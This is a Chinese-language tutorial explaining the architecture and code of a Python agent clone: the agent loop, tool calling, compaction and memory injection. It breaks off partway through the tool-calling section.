
## 目录

1. [第一层：这个项目是什么？](#第一层这个项目是什么)
2. [第二层：整体架构图](#第二层整体架构图)
3. [第三层：核心模块详解（运行链追踪）](#第三层核心模块详解运行链追踪)
   - [1. Agent Loop — 用户输入 "帮我读 README.md"](#1-agent-loop--agent-主循环)
   - [2. Tool Calling — LLM 怎么知道该用 Edit 而不是 Write](#2-tool-calling--工具调用系统)
   - [3. Permission System — Bash "sudo apt install nginx" 完整链](#3-permission-system--权限系统)
   - [4. Prompt Builder — 启动时系统提示怎么拼出来](#4-prompt-builder--系统提示构建)
   - [5. Skill System — 触碰 .py 文件自动激活 code-review](#5-skill-system--技能插件系统)
   - [6. Memory — "帮我改 config.py" 记忆检索注入 + 时效标记](#6-memory--记忆系统)
   - [7. Context Compression — 30 轮对话触发 AutoCompact](#7-context-compression--上下文压缩)
   - [8. Session/Dream — 对话记录、恢复、崩溃修复、元数据](#8-session--会话管理)
   - [9. Background Tasks — 后台任务 + Autonomous Agent 自主任务发现 + Idle/Shutdown 状态机](#9-background-tasks--后台任务)
   - [10. Hook System — 27 个事件 + 4 种命令 + 异步/会话/Frontmatter 子系统](#10-hook-system--agent-生命周期的插件系统)
   - [11. Multi-Agent Collaboration — 团队创建 + 消息通信 + 子 Agent 生成](#11-multi-agent-collaboration--团队创建--消息通信--子-agent-生成)
   - [12. MCP Protocol — JSON-RPC 2.0 网关 + 工具代理 + 资源管理 + ToolSearch](#12-mcp-protocol--json-rpc-20-网关--工具代理--资源管理)
   - [13. Worktree Isolation — Git 工作区隔离 + 并行实验](#13-worktree-isolation--git-工作区隔离--并行实验)
   - [14. ClaudeMD Hierarchical Loading — 三层加载 + 条件规则延迟激活](#14-claudemd-hierarchical-loading--三层加载--条件规则延迟激活)
   - [15. Tool Reference — Read/Glob/Grep/Bash/PowerShell/TodoWrite/WebFetch/WebSearch/AskUserQuestion/PlanMode/NotebookEdit/Brief/TerminalCapture/VerifyPlan/Config](#15-tool-reference--独立工具速查)
   - [16. Failure Handling — 重试退避 + 轮次上限 + 空响应 + 参数校验 + 中断](#16-failure-handling--agent-崩不掉的五道闸-)


---

## 第一层：这个项目是什么？

### 一句话定义

**Mini-Agent 是 Claude Code CLI 的 Python 复刻版** —— 一个可以用自然语言驱动、自主调用工具完成任务的 AI 编程助手。



### 为什么这个项目对你很重要？

它包含了 **AI Agent 的几乎所有核心概念**：

| 概念 | 对应模块 | 面试权重 |
|------|----------|----------|
| Agent Loop | `agent/loop.py` | ⭐⭐⭐⭐⭐ |
| Tool Calling | `tools/` | ⭐⭐⭐⭐⭐ |
| Prompt Engineering | `prompt/builder.py` | ⭐⭐⭐⭐⭐ |
| Memory / RAG | `memory/` | ⭐⭐⭐⭐⭐ |
| Plugin / Skill 系统 | `skills/` | ⭐⭐⭐⭐ |
| Hook / 生命周期插件 | `hooks/` | ⭐⭐⭐⭐ |
| Context Window 管理 | `compact/` | ⭐⭐⭐⭐ |
| Session 管理 | `session/` | ⭐⭐⭐ |

**学透这一个项目，你面试能讲的东西就非常多了。**

### 只用了两个外部依赖

```
anthropic >= 0.80.0       ← 调用 LLM 的 SDK
python-dotenv >= 1.0.0    ← 读取 .env 配置文件
```

其余全部用 Python 标准库（`asyncio`、`os`、`json`、`pathlib`...），没有数据库，没有 Web 框架，非常干净。

### 术语约定

这三个词在文档里反复出现，先统一一下：

| 术语 | 含义 | 代码对应 |
|------|------|---------|
| **每轮** | 一次 LLM API 调用 | `_run_loop()` 的 `while True` 迭代一次 |
| **每次对话** | 一个用户输入 → Agent 完成回复 | `AgentLoop.run()` 一次完整的进入→返回 |
| **会话** | 程序从启动到退出的整个生命周期 | `main.py` 的整个进程 |

```
会话 = 程序启动到退出
  ├── 对话 1: "帮我读 README"
  │     ├── 第 1 轮: LLM → Read → 结果
  │     ├── 第 2 轮: LLM → "文件内容是..."
  │     └── 结束（无 tool_use，return）
  ├── 对话 2: "改一下端口号"
  │     ├── 第 1 轮: LLM → Read → 结果
  │     ├── 第 2 轮: LLM → Edit → 结果
  │     └── 第 3 轮: LLM → "改好了"
  └── /exit → 会话结束
```

---

## 第二层：整体架构图

```
┌─────────────────────────────────────────────────────────┐
│                      main.py（入口）                      │
│               build_everything() 组装所有组件              │
└────────────────────┬────────────────────────────────────┘
                     │
        ┌────────────┼────────────┐
        │            │            │
        ▼            ▼            ▼
┌───────────┐ ┌──────────┐ ┌──────────┐
│  Prompt   │ │  Agent   │ │  Tools   │
│  Builder  │ │  Loop    │ │  系统    │
│  系统提示  │ │  主循环   │ │  31个工具 │
└─────┬─────┘ └────┬─────┘ └────┬─────┘
      │            │            │
      │   ┌────────┴────────┐   │
      │   │  上下文压缩系统   │   │
      │   │ Compact / Micro │   │
      │   └────────┬────────┘   │
      │            │            │
      ▼            ▼            ▼
┌─────────────────────────────────────────────────────────┐
│                      支撑系统                             │
│  Memory(记忆) │ Skills(技能) │ Tasks(后台任务) │ Session  │
│  Hooks(钩子)  │ CLAUDE.md   │ Transcript      │ DreamService │
└─────────────────────────────────────────────────────────┘
```

### 启动流程

```
main.py:build_everything(config)
  │
  ├── ClaudeMdLoader           ← 加载 CLAUDE.md 指令文件（从用户目录 + 项目目录）
  ├── DreamService             ← 自动记忆提取服务（存储记忆）
  ├── MemoryStore              ← 加载 memory/ 目录下所有记忆文件
  ├── SkillLoader              ← 加载 .claude/skills/*/SKILL.md
  ├── TaskStore + TaskRunner   ← 后台任务系统（启动后台子进程/子Agent）
  ├── TranscriptStore          ← 对话记录存储 (JSONL 格式)
  ├── SessionResume            ← 会话恢复管理器
  ├── ToolRegistry             ← 注册全部工具到一个字典里
  ├── Hook 系统加载             ← 从 settings.json 加载所有 hook 事件配置
  ├── PromptBuilder            ← 接收上面所有组件，准备动态构建系统提示
  └── AgentLoop                ← 接收配置和所有组件，启动主循环
```

**设计模式：依赖注入** — 所有组件在 `build_everything()` 中创建并注入，而不是在各自模块中硬编码依赖。这样做的好处是：测试时可以轻松替换任何一个组件。

---

## 第三层：核心模块详解（源码直链追踪）

> 每个模块用一条命令从头追到尾。不画抽象流程图——直接看代码在哪定义、在哪收集、在哪使用。

---

### 1. Agent Loop — "帮我读 README.md" ⭐⭐⭐⭐⭐

**第 1 步：`main.py` 收用户输入 → `loop.py` 启动 AgentLoop.run() → 内部 while True 循环 → LLM 返回 tool_use → 执行工具 → 结果回传 → 循环继续或结束**

所属文件：`agent/loop.py` — `AgentLoop.run()` → `_run_loop()` → `_call_llm()` → `_execute_tool()`

`main.py` 的 `run_interactive()` 创建 AgentLoop 后调 `run()`，内部 `_run_loop()` 是核心 while True：每轮先做 micro-compact + task poll + inbox poll，然后调 `_call_llm()` 发 API 请求。LLM 返回后解析 text/tool_use，有 tool_use 就执行，没 tool_use 就结束。

---

#### 第 1 步：main.py 等到用户打字，交给 AgentLoop

[main.py:224-260](main.py#L224-L260)：

```python
user_input = input("> ").strip()
async for chunk in loop.run(user_input):    # 把用户输入交给 AgentLoop
    print(chunk, end="", flush=True)        # 收到一段就打印一段——打字机效果
```

> `input()` 阻塞等待，直到用户按回车。然后 `loop.run()` 是一个异步生成器——LLM 每吐出一个字，就 yield 回来，main 立刻打印。用户看到字一个一个蹦出来。

---

#### 第 2 步：AgentLoop.run() — 准备运行环境和依赖

[agent/loop.py:96-139](agent/loop.py#L96-L139)：

```python
async def run(self, user_message, system_prompt=None):
    context = ToolUseContext(                     # 工具执行时需要的环境信息
        working_dir="e:/xqtd/cc-haha-main",      # 当前工作目录——所有相对路径的基准
        abort_signal=asyncio.Event(),             # Ctrl+C 取消信号
    )
    context.messages = [{"role":"user", "content": user_message}]

    sp = self.prompt_builder.build(user_message)  # 拼系统提示（见 Prompt Builder 模块）
    tools = self.tool_registry.get_tool_schemas()  # 31 个工具的 name+description+schema

    async for chunk in self._run_loop(state, sp, tools):
        yield chunk       # ← 把 _run_loop 的输出传给 main.py
```

> 这里做的事情就叫"依赖注入的产物"——AgentLoop 在构建时已经拿到了所有组件（ToolRegistry、PromptBuilder、PermissionContext...），run() 只是把它们用起来。

---

#### 第 3 步：_run_loop() — 每轮的步骤（每轮 = 一次 LLM API 调用）

[agent/loop.py:143-303](agent/loop.py#L143-L303)：

```python
async def _run_loop(self, state, system_prompt, tools):
    while True:          # ← 靠 return 退出。什么时候 return？LLM 不再调工具时

        # ━━━━ 第 1 轮（共 N 轮，N 取决于 LLM 调了几次工具）━━━━

        # 步骤 1: TaskPoller 轮询 [line 162]
        self.task_poller.poll_and_inject(context.messages)
```

> 检查所有后台任务状态。如果有刚完成的任务，自动把完成通知作为 tool_result 注入消息列表。
> LLM 下一轮 API 调用时就能看到任务结果了。没有后台任务时跳过，零成本。

```python
        # 步骤 2: tool_result_budget [line 168]
        context.messages = self._apply_tool_result_budget(context.messages)
```

> 单个工具结果超过 5 万字符时，把内容写到临时文件里，消息列表里只留文件路径和预览。
> 防止某一次 Read 返回了一个 10 万行的文件把上下文撑爆。
> 第 1 轮还没有工具结果，跳过。

```python
        # 步骤 3: MicroCompact [line 171]
        context.messages = self.micro_compact.compact(context.messages)
```

> 免费的上下文清理。遍历消息列表，找到 type="tool_result" 的块，不在最近 2 个之内的，把 content 替换为 `"[Old tool result content cleared]"`。
> 5000 字符变 35 字符。LLM 还能看到"我调用过这个工具"，但看不到具体内容了。
> 不调 LLM，纯字符串操作，零成本。

```python
        # 步骤 4: AutoCompact [line 174]
        context = await self.compact_manager.check_and_compact(context, ...)
```

> 检查是否真的快满了。估算 token 数（所有消息字符总长÷2），和阈值 144K 比较。
> 超过阈值 → 调用 LLM 把早期对话总结成一段摘要。付费操作，不轻易触发。

```python
        # 步骤 5: 记忆检索 [line 184]
        await self._inject_memories(context.messages, turn)
```

> 每轮根据最新用户消息检索相关记忆，注入为 system-reminder。第 1 轮可能 1-3 条，后面几轮 already_surfaced 过滤后通常没有新的。

```python
        # 步骤 6: 消息规范化 [line 191]
        context.messages = self._normalize_messages(context.messages)
```

> 在发给 LLM 之前清理消息列表：合并连续的同角色 user 消息（因为工具结果也是 user 角色）、过滤掉 content 为空的 assistant 消息（API 不接受）、过滤 thinking 块（DeepSeek 的草稿纸，下一轮不需要也不能传）。
>
> 为什么工具结果是 user 角色？Anthropic API 只认 user 和 assistant 两个角色。从 LLM 视角看，工具结果和用户说的话都是"外部来的信息"，统一归为 user。

```python
        # 步骤 7: 调用 LLM [line 193]
        response = await self._call_llm(system_prompt, context.messages, tools)
```

[agent/loop.py:460-474](agent/loop.py#L460-L474) — `_call_llm()` 内部：

```python
async def _call_llm(self, system_prompt, messages, tools):
    response = await self.client.messages.create(
        model="deepseek-v4-pro",
        max_tokens=8000,         # LLM 最多回复 8000 token
        system=system_prompt,    # 系统提示（~3000-5000 字符，由 PromptBuilder 拼出）
        messages=messages,       # 对话历史（用户说的话 + 之前工具执行的结果）
        tools=tools,             # 31 个工具的 name+description+input_schema
    )
    return response
```

> 一次 API 调用，三样东西一起发给 LLM。system 是一次性的告诉 LLM"你的角色和规则"，messages 是当前对话的所有上下文，tools 是 LLM 可以调用的所有工具列表。

```python
        # 步骤 8: 解析 LLM 回复 [line 199]
        for block in response.content:
            if block.type == "text":               # 文本 → 输出给用户看
                yield block.text
            elif block.type == "tool_use":          # 工具调用 → 收集起来稍后执行
                tool_uses.append(block)
```

> LLM 的一个回复里可以同时包含多个 block——一段文字解释 + 一个 Read 调用 + 一个 Grep 调用，全在一个 response 里。text 块直接展示给用户，tool_use 块收集起来批量执行。

```python
        # 把 assistant 消息加入对话历史
        context.messages.append({
            "role": "assistant",
            "content": [block for block in response.content
                        if block.type != "thinking"]  # thinking 是草稿纸，排除
        })
```

> 为什么要排除 thinking？thinking 块是 DeepSeek 特有的"内心独白"（"用户要读文件，我应该用 Read 工具..."），带有签名校验。对话一旦被修改（加工具结果），签名失效，下次传回去会报 API 错误。

```python
        # 步骤 9: 检查是否结束 [line 230]
        if not tool_uses:
            return    # ← 退出 while True，循环结束，任务完成
```

> LLM 只返回了文本没有调任何工具 → 任务完成。

```python
        # 步骤 10: 分区执行 [line 237]
        batches = self._partition_tool_calls(tool_uses)
```

[agent/loop.py:376-404](agent/loop.py#L376-L404) — `_partition_tool_calls()` 内部：

```python
def _partition_tool_calls(self, tool_uses):
    for tu in tool_uses:
        tool = self.tool_registry.get(tu.name)
        is_safe = tool.is_concurrency_safe(input_data)
        if is_safe and batches and batches[-1]["is_concurrency_safe"]:
            batches[-1]["blocks"].append(tu)    # 追加到当前并行 batch
        else:
            batches.append({"is_concurrency_safe": is_safe, "blocks": [tu]})
    return batches
```

> 如果 LLM 同时要求 Read(a.py) + Read(b.py) + Write(c.py)：
> - 前两个 Read 都是 `concurrency_safe=True`，合并到一个 batch，用 `asyncio.gather` 同时执行
> - Write 是 `concurrency_safe=False`，单独一个 batch，等前面跑完再执行
> - 节约时间：两个 Read 并行，总耗时 = 慢的那个，而不是两个相加

```python
        # 步骤 11: 执行工具 [line 243]
        tool, result = await self._execute_tool(tool_use, context)
```

[agent/loop.py:478-540](agent/loop.py#L478-L540) — `_execute_tool()` 内部：

```python
async def _execute_tool(self, tool_use, context):
    tool = self.tool_registry.get(tool_use.name)    # 按名字从注册表找工具实例

    input_data = tool_use.input                      # LLM 给的参数（做什么）

    # 权限检查（见权限系统模块）
    if self.permission_context:
        permission_result = await self._check_permission(tool_name, input_data)
        if permission_result.behavior == "deny":
            return (tool, ToolResult(is_error=True, content="Permission denied"))
```

> `tool_use.input` 来自 LLM，比如 Read 的 `{"file_path":"README.md"}`。
> 它和 `context`（Agent Loop 给的运行环境）是分开的两个参数。

```python
    result = await tool.call(input_data, context)    # 真正执行
    return (tool, result)
```

```python
        # 步骤 12: 工具结果追加到消息列表 [line 278]
        context.messages.append({
            "role": "user",                          # ← 工具结果是 user 角色！
            "content": [tool.map_result_to_block_param(result, tool_use.id)]
        })
```

```python
        # 步骤 13: 条件规则和技能发现 [line 287]
        touched_files = self._collect_touched_files(tool_uses)
        if self.claude_md_loader:
            self.claude_md_loader.activate_rules_for_paths(touched_files)
        if self.skill_loader:
            self.skill_loader.activate_conditional_for_paths(touched_files, cwd)
```

> 每次工具执行后，检查触碰了什么文件。如果 CLAUDE.md 或 Skill 有匹配的条件规则（`paths: ["*.py"]`），激活它们。下次 LLM 调用时，系统提示里就会包含新激活的规则或技能指令。条件规则不是启动时就注入的，是"碰到了才激活"。 如果不碰 .py 文件，LLM 永远不看到这条规则，省 token。碰了，规则立刻激活，后续轮次生效
> 为什么不llm返回edit某个py，但是还没有调用edit，在这个时候激活？因为条件规则注入的是系统提示，影响的是 LLM 行为，不影响工具执行。llm返回{"type": "tool_use", "name": "Edit", "input": {"file_path": "foo.py", "old_string": "x=1", "new_string": "x=2"}} Edit 工具只是机械地执行字符串替换

#### 循环的本质：Agentic Search — 为什么不需要 RAG？

回头看这个 `while True` 循环，它不只是"执行工具"的流水线。它本身就是 **Agentic Search（智能搜索）** 的引擎：

```
用户问："config 里那个超时参数在哪定义的？"

第 1 轮：LLM 调 Grep(pattern="timeout")           → 返回 80 条结果，太多
第 2 轮：LLM 思考 → 改写 Grep(pattern="timeout.*config")  → 15 条
第 3 轮：LLM 再思考 → Grep(pattern="timeout_ms|TIMEOUT")  → 3 条
第 4 轮：LLM 读其中 1 个文件 → 找到答案，return 文本给用户
```

**不是 Grep 聪明，是循环聪明。**

- Grep 只是纯字符串匹配（Python `re` 逐行扫），零智能
- 但 LLM 在每一轮都能**看到上一轮的搜索结果**，像人一样："不对，范围太宽了，我换个关键词试试"
- 这个"搜索 → 观察 → 改写查询 → 再搜索"的闭环，就是 Agentic Search
- **它不需要 Embedding、不需要向量数据库、不需要 RAG pipeline**——`while True` 循环本身就是检索机制

对比传统 RAG：

| | RAG | Agentic Search（本项目的做法） |
|---|---|---|
| **基础设施** | embedding 模型 + 向量数据库 | 零——只有 `while True` + Grep |
| **检索方式** | 一次性语义匹配 | 多轮迭代，逐步逼近 |
| **改写 Query** | 需要额外的 Query Rewriter 模块 | **不需要**——LLM 看到结果后自然就会改写 |
| **精度** | 取决于 embedding 质量和 top-K | 取决于 LLM 能迭代多少轮 |
| **能否达到/超过 RAG** | — | ✅ 模型不断改写查询，效果可达到甚至超过传统 Embedding 检索 |

> **这就是 Claude Code 不用 RAG 的原因。** Claude Code 用的也是同一套：Agent + Grep/ripgrep，靠模型在循环里不断改写查询，而不是靠 embedding 一次匹配。你的 mini-agent 用 `while True` + Python `re`，原理完全一致。

---

#### 整条链回顾

#### 整条链回顾

```
╔══════════════════════════════════════════════════════════════════╗
║                      Loop 前 —— 启动 & 准备                      ║
╚══════════════════════════════════════════════════════════════════╝

main.py: build_everything() —— 按 AgentLoop 参数顺序逐层创建
  │
  │  依赖规则: 被依赖的先创建，消费者后创建。PromptBuilder 依赖其他组件，
  │  所以它虽然在 AgentLoop 参数里排中间，但创建时机最晚。
  │
  ├── 💿 启动配置 ──────────────────────────────────────────
  │   └── 加载 .env → Config（API key、模型名、base URL）
  │
  ├── 🔧 运行时 ────────────────────────────────────────────
  │   ├── ToolRegistry.register_all([Read, Edit, Write, Bash, ...共25个])
  │   └── TaskStore + TaskRunner + TaskPoller → 后台任务系统就绪
  │
  ├── 📝 注入文本（数据源，依赖简单，先创建）─────────────────
  │   ├── ClaudeMdLoader.load_all() → 层级加载 CLAUDE.md
  │   │     User(~/.claude/) → Project(根→CWD每层) → Local(CLAUDE.local.md)
  │   ├── SkillLoader.load_all() → 扫描 .claude/skills/*/SKILL.md
  │   │     ├── 无条件技能 → 注入系统提示
  │   │     └── 条件技能（有 paths） → 放入"待激活区"
  │   └── MemoryStore → 读 memory/ 下所有 .md 文件
  │
  ├── 💾 持久化 ────────────────────────────────────────────
  │   ├── TranscriptStore → 对话内容存储 (JSONL)
  │   │     <project>/a1b2c3d4e5f6.jsonl ← 每条消息逐行追加
  │   │     <project>/a1b2c3d4e5f6/subagents/ ← 子 Agent 转录
  │   ├── SessionMetadata → sessions/index.json
  │   │     存会话的"目录卡片"（标题/标签/时间戳），不存对话内容
  │   ├── SessionResume → 依赖 TranscriptStore，读 JSONL 恢复对话
  │   └── DreamService  → 跨会话整理记忆（依赖 TranscriptStore）
  │
  ├── 📝 注入文本（消费者，依赖上面的组件，最后创建）─────────
  │   └── PromptBuilder(tool_registry, skill_loader, memory_store,
  │                      claude_md_loader, session_resume)
  │        2 个构造参数 = 数据源，build() 时才拼成 13 段文本:
  │          tool_registry  ──→ ②(环境信息) + ⑥(技能引导)
  │          skill_loader   ──→ ⑥(技能引导)
  │          memory_store   ──→ ⑦(记忆索引 MEMORY.md)
  │          claude_md_loader ─→ 条件: CLAUDE.md 内容 insert(0)
  │          session_resume ──→ 条件: Session 摘要 append
  │        其余 ①③④⑤⑧⑨⑩⑪⑫⑬ 是硬编码文本
  │
  ├── 🔒 运行时拦截 ────────────────────────────────────────
  │   ├── PermissionContext → 从 settings.json 加载权限规则
  │   └── Hook 配置 → 从 settings.json 加载所有 hook 事件
  │
  └── 组装: AgentLoop 按角色分组的参数顺序注入 ──────────────
        │
        AgentLoop(
          # 💿 启动配置
          config,
          # 🔧 运行时引擎
          tool_registry,_execute_tool() 时按名字取工具实例执行
          task_poller,
          # 📝 注入文本
          prompt_builder,
          claude_md_loader,触碰 .py 时激活条件技能,
          skill_loader,触碰 .py 时激活条件技能,
          # 🔒 运行时拦截
          permission_context,
          hook_configs,
          # 💾 持久化
          transcript_store,
          session_metadata,
        )
        │
        │  📝 注入文本 = 影响 LLM 看到的系统提示/消息内容
        │  🔧 运行时   = 在 Agent Loop 运行期间被调用，控制行为
        │  🔒 运行时   = 工具执行前拦截（权限）或事件触发（hook）
        │  💾 持久化   = 写磁盘（JSONL / index.json）
        │  💿 启动配置 = 一次性配置，不参与运行时循环
        │
main.py: DreamService.should_run()? → 过三道门 → fork 子Agent 整理记忆
  │
  ├── 24h 时间门 ✓  →  5 sessions 门 ✓  →  无并发锁 ✓  →  run_dream()
  │     (不通过则跳过，零成本)
  │
  ▼
main.py: while True:  ← 等待用户输入的循环（每次迭代 = 一次对话，不是一个 LLM 调用）
  │
  ├── input("> ") → 阻塞等待用户输入
  │
  ▼
AgentLoop.run(user_input):
  │
  ├── 创建 ToolUseContext（working_dir、abort_signal）
  ├── PromptBuilder.build(user_input) → 组装系统提示 (~18KB)
  │     静态7段 + 动态13段（见下）+ CLAUDE.md + Session摘要
  │     ┌─────────────────────────────────────────────┐
  │     │ 动态13段（始终存在的 base list）:              │
  │     │   ① 工具结果提醒                              │
  │     │   ② 环境信息（工作目录、平台、模型名）          │
  │     │   ③ 系统提醒（<system-reminder> 标签说明）     │
  │     │   ④ Hook 说明                                │
  │     │   ⑤ 语言适配（用户用什么语言就回什么）          │
  │     │   ⑥ 技能引导（可用 /code-review 等）           │
  │     │   ⑦ 记忆索引 + 使用说明（MEMORY.md 全文）      │
  │     │   ⑧ MCP 工具约定                              │
  │     │   ⑨ Agent 协作（TeamCreate/SendMessage）      │
  │     │   ⑩ Worktree 隔离                             │
  │     │   ⑪ ToolSearch 发现                           │
  │     │   ⑫ VerifyPlanExecution 验证                  │
  │     │   ⑬ TerminalCapture 终端捕获                  │
  │     │                                              │
  │     │ 条件追加（有就放，没有就跳）:                   │
  │     │   + CLAUDE.md 内容 → insert(0) 插到最前面      │
  │     │   + Session 摘要  → append 末尾               │
  │     │   + extra_context → append 末尾               │
  │     └─────────────────────────────────────────────┘
  ├── ToolRegistry.get_tool_schemas() → 25个工具的 name+desc+schema
  ├── TranscriptStore 记录 session 元数据 + 保存用户消息
  └── 进入 _run_loop()

╔══════════════════════════════════════════════════════════════════╗
║                      Loop 中 —— 主循环                           ║
╚══════════════════════════════════════════════════════════════════╝

_run_loop() while True:
  │
  ├─────────────────── 第 1 轮 ───────────────────┤
  │                                               │
  ├── ① TaskPoller 轮询（无后台任务则跳过）         │
  ├── ② tool_result_budget（第1轮无工具结果，跳过） │
  ├── ③ MicroCompact（第1轮无工具结果，跳过）        │
  ├── ④ AutoCompact 检查（token 远未超阈值，跳过）   │
  ├── ⑤ 记忆检索（根据用户消息调 LLM 选相关记忆注入）│
  ├── ⑥ 消息规范化（合并连续user、过滤空assistant、  │
  │     过滤 thinking 块）                          │
  ├── ⑦ 调用 LLM（system + messages + tools）       │
  ├── ⑧ 解析: text(yield给main展示) + tool_use(收集) │
  ├── ⑨ 检查是否结束 → 有 tool_use，继续            │
  ├── ⑩ 分区工具调用（Read 并行batch，Write 单独）   │
  ├── ⑪ execute_tool():                             │
  │     PreToolUse Hook → 权限检查 → tool.call()    │
  ├── ⑫ 工具结果追加到 messages（role: "user"）      │
  ├── ⑬ 条件规则/技能发现（触碰 .py？激活对应规则）  │
  │                                               │
  ├─────────────────── 第 2 轮 ───────────────────┤
  │                                               │
  ├── ① TaskPoller 轮询                             │
  ├── ② tool_result_budget（结果不超5万字，跳过）    │
  ├── ③ MicroCompact（仅1个结果，保留最近5个，跳过） │
  ├── ④ AutoCompact 检查                            │
  ├── ⑤ 记忆检索（already_surfaced 过滤，无新的跳过）│
  ├── ⑥ 消息规范化                                  │
  ├── ⑦ 调用 LLM（消息里包含了上一轮的文件内容 +     │
  │     新激活的条件规则）                           │
  ├── ⑧ 解析: 只有 text，没有 tool_use               │
  └── ⑨ 检查是否结束 → 无 tool_use → return 退出    │
                                                  │
╔══════════════════════════════════════════════════╗
║                    Loop 后                        ║
╚══════════════════════════════════════════════════╝

_run_loop() return → AgentLoop.run() 结束 → async for 退出
  │
  ▼
main.py: 收到最终文本 → print() → 用户看到结果
  │
  ├── 对话结束，TranscriptStore 已保存完整对话记录
  │    （每次 assistant 回复 + 工具结果后都实时追加 JSONL）
  │
  ├── MemoryExtractor: 启动子 Agent 分析刚结束的对话
  │    → 有值得记住的新信息？
  │    → 写新 .md 到 memory/ → 更新 MEMORY.md 索引
  │    → 没有则跳过
  │
  └── 回到 while True 顶部 → input() 等待下一条用户输入
       │
       ├── 用户输入新问题 → 再次进入 AgentLoop.run()
       └── 用户输入 /exit 或 Ctrl+C → 程序退出
```

> **关键点：**
> - **Loop 前**所有组件创建一次，整个程序生命周期复用——不是每次对话都重建
> - **Loop 中** `while True` 靠 `return` 退出，不是靠条件判断
> - **Loop 后** MemoryExtractor 是每次对话都跑（轻量），DreamService 是启动时跑一次（重量，有过门条件）
> - Transcript 保存在 Loop 中的 ⑦⑫ 步骤实时追加，不受 compact 影响——compact 只缩内存中的 messages，不动磁盘上的 JSONL
> - **Agentic Search**：`while True` 让 LLM 可以"搜索 → 看结果 → 改写查询 → 再搜索"，不需要 RAG 或向量数据库
### 2. Tool Calling — "把 config.py 的 port=3000 改成 8080" ⭐⭐⭐⭐⭐

**第 2 步：`edit_tool.py` 定义 EditTool → `main.py` 注册到 ToolRegistry → `registry.py` 转 schema → `loop.py` 发给 LLM → LLM 返回 tool_use → `_execute_tool()` 执行 → 结果注入 messages**

所属文件：`tools/edit_tool.py` — `EditTool.call()` → `ToolResult.to_block_param()`
        `tools/registry.py` — `ToolRegistry.get_tool_schemas()`
        `agent/loop.py` — `_execute_tool()` → `tool.call()`

`ToolRegistry.get_tool_schemas()` 把 Tool 对象的 name/description/input_schema 转成 Anthropic API 格式的 tools 参数。LLM 返回 tool_use block 后，`_execute_tool()` 从 registry 取出 Tool 实例，调 `tool.call(input_data, context)` 执行，结果通过 `map_result_to_block_param()` 序列化为 tool_result 注入 messages。

---

#### 第 1 步：edit_tool.py 里定义工具的"名片"

[tools/edit_tool.py:10-25](tools/edit_tool.py#L10-L25)：

```python
class EditTool(Tool):
    name = "Edit"
    description = "Perform exact string replacement in a file..."
```

> `name` 和 `description` 是给 LLM 看的。LLM 通过这行文字理解"这个工具能干什么"。
> 如果 description 写错了（比如写成了 "Creates new files"），LLM 就永远不会选它来修改文件。
> description 就是 LLM 选择工具的唯一依据。

```python
    def input_schema(self):
        return {
            "type": "object",
            "properties": {
                "file_path":  {"type": "string", "description": "要修改的文件"},
                "old_string": {"type": "string", "description": "要被替换的文本"},
                "new_string": {"type": "string", "description": "替换成什么"},
            },
            "required": ["file_path", "old_string", "new_string"],
        }
```

> `input_schema` 告诉 LLM 传参的格式。`"type":"object"` 表示传一个对象，`"properties"` 列了三个字段，`"required"` 表示三个都必须填。
> 这就是 JSON Schema——用 JSON 写的函数签名，相当于 Python 的 `def edit(file_path: str, old_string: str, new_string: str)`，但是给 LLM 看的。

```python
    async def call(self, input_data, context):
        # 实际执行：读文件 → 找 old_string → 替换 → 写回
        ...
```

> `call()` 是真正干活的代码。LLM 只负责选工具和给参数，不负责执行——执行是 Agent Loop 调 `call()` 来做的。

---

#### 第 2 步：main.py 把 31 个工具实例收集到一个注册表

[main.py:102-141](main.py#L102-L141)：

```python
registry = ToolRegistry()
registry.register_all([
    EditTool(),      # ← 实例对象，自带 name/description/input_schema/call
    ReadTool(),
    BashTool(),
    ...31个
])
loop = AgentLoop(config, registry, ...)
```

> 每个工具是一个类实例。注册表就是一个字典：`{"Edit": EditTool实例, "Read": ReadTool实例, ...}`。

---

#### 第 3 步：registry.py 把工具实例拆成"给 LLM 看的"格式

[tools/registry.py:38-51](tools/registry.py#L38-L51)：

```python
# registry.py
class ToolRegistry:
    def __init__(self):
        self._tools = {}             # 内部存工具的字典

    def get_all(self):
        return list(self._tools.values())   # self._tools —— 就是自己的字典

def get_tool_schemas(self):
    schemas = []
    for tool in self.get_all():            # 遍历 31 个实例
        schemas.append({
            "name": tool.name,             # "Edit"
            "description": tool.description, # "Perform exact string..."
            "input_schema": tool.input_schema(), # {type:"object", properties:{...}}
        })
    return schemas
```

> 为什么多了这一步？Tool 对象除了 name/description/schema 还有 `call()` 和权限标记——那些是给 Agent Loop 用的，不是给 LLM 看的。这一步把"给 LLM 看的"拆出来变成纯 JSON，"给 Agent Loop 用的"留在对象里。

---

#### 第 4 步：loop.py 把工具列表塞进 API 请求

[agent/loop.py:120](agent/loop.py#L120) → [agent/loop.py:467-473](agent/loop.py#L467-L473)：

```python
# loop.py
class AgentLoop:
    def __init__(self, config, tool_registry, ...):
        self.tool_registry = tool_registry   # ← 存到 self 上，在这个类的任何方法里都能用

    async def run(self, user_message):
        tools = self.tool_registry.get_tool_schemas()  #  31 个工具 dict

    async def _execute_tool(self, tool_use, context):
        tool = self.tool_registry.get(tool_use.name)   # ← 这里也要用

# _call_llm() 里:
response = await client.messages.create(
    model="deepseek-v4-pro",
    messages=[{"role":"user","content":"把 config.py 的 port=3000 改成 8080"}],
    tools=tools,    # ← 31 个工具全在这，每次 LLM 调用都传
)
```

> tools 列表每次 LLM 调用都作为参数传入。LLM 看到这 31 个描述，自己判断该用哪个。

---

#### 第 5 步：LLM 看了所有 description，自己选 Edit

LLM 收到 31 个工具的描述后，内部推理（训练出的能力，不是代码逻辑）：

```
"用户要改文件内容 →
  Read  描述说 'Reads a file' → 只能读不能改 → 排除
  Write 描述说 'Creates or overwrites' → 需要整文件替换 → 太粗暴 → 排除
  Edit  描述说 'Perform exact string replacement' → 正是我需要的 → 选 Edit"
```

LLM 返回：

```json
{
  "type": "tool_use",
  "name": "Edit",
  "input": {"file_path": "config.py", "old_string": "port=3000", "new_string": "port=8080"}
}
```

> **关键点：LLM 选工具的决策全部基于 description。** 如果两个工具的 description 太像（比如 Edit 和 Write 的描述都含 "modify files"），LLM 就可能选错。这也是为什么每个工具的 description 需要精确描述边界。

---

#### 第 6 步：Agent Loop 根据 LLM 的选择去注册表找工具执行

[agent/loop.py:485-533](agent/loop.py#L485-L533)：

```python
tool = self.tool_registry.get("Edit")    # 从注册表取出 EditTool 实例
input_data = {
    "file_path": "config.py",
    "old_string": "port=3000",
    "new_string": "port=8080",
}                                        # ← LLM 给的，"做什么"
